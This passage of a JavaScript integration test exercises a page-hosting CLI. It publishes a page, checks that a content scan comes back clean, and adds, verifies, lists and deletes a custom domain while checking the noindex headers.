  r = await runCliV16(['publish', htmlPath, '--name', 'v16-cli', '--slug', 'v16-cli-page', '--base64', '--allow-index', '--json'], env, tmp);
  assert.equal(r.status, 0, r.stderr);
  const pub = JSON.parse(r.stdout);
  assert.equal(pub.site.allowIndex, true);
  assert.equal(pub.site.scanStatus, 'clean');
  const siteId = pub.site.id;
  const pubPage = await fetch(`${baseUrl}/p/v16-cli-page/`);
  assert.equal(pubPage.status, 200);
  assert.ok((await pubPage.text()).includes('v16 cli base64'));
  assert.ok(pubPage.headers.get('x-robots-tag')); // platform share remains noindex

  r = await runCliV16(['scan', siteId, '--json'], env, tmp);
  assert.equal(r.status, 0, r.stderr);
  assert.equal(JSON.parse(r.stdout).scan.status, 'clean');

  r = await runCliV16(['domain', 'add', siteId, 'Shop.Example.com', '--json'], env, tmp);
  assert.equal(r.status, 0, r.stderr);
  const added = JSON.parse(r.stdout);
  const domain = added.domain;
  assert.equal(domain.hostname, 'shop.example.com');
  assert.equal(domain.status, 'pending');
  assert.equal(domain.tls.status, 'pending_domain_verification');
  assert.ok(domain.verification.txtValue.startsWith('fd-pages-verify='));
  expectedToken = domain.verification.txtValue.slice('fd-pages-verify='.length);

  r = await runCliV16(['domain', 'verify', siteId, domain.id, '--json'], env, tmp);
  assert.equal(r.status, 0, r.stderr);
  const verified = JSON.parse(r.stdout);
  assert.equal(verified.domain.status, 'active');
  assert.equal(verified.domain.tls.status, 'edge_activation_required');

  r = await runCliV16(['domain', 'list', siteId, '--json'], env, tmp);
  assert.equal(r.status, 0, r.stderr);
  assert.equal(JSON.parse(r.stdout).domains.length, 1);

  r = await runCliV16(['domain', 'list', '--all', '--json'], env, tmp);
  assert.equal(r.status, 0, r.stderr);
  assert.equal(JSON.parse(r.stdout).domains.length, 1);

  const hostPage = await rawRequest(baseUrl, '/', { headers: { Host: 'shop.example.com' } });
  assert.equal(hostPage.status, 200);
  assert.ok(hostPage.body.includes('v16 cli base64'));
  assert.equal(hostPage.headers['x-robots-tag'], undefined); // allow_index removed noindex on custom domain

  r = await runCliV16(['domain', 'delete', siteId, domain.id, '--json'], env, tmp);
  assert.equal(r.status, 0, r.stderr);
  assert.equal(JSON.parse(r.stdout).ok, true);
  r = await runCliV16(['domain', 'list', siteId, '--json'], env, tmp);
  assert.equal(r.status, 0, r.stderr);
  assert.equal(JSON.parse(r.stdout).domains.length, 0);
});
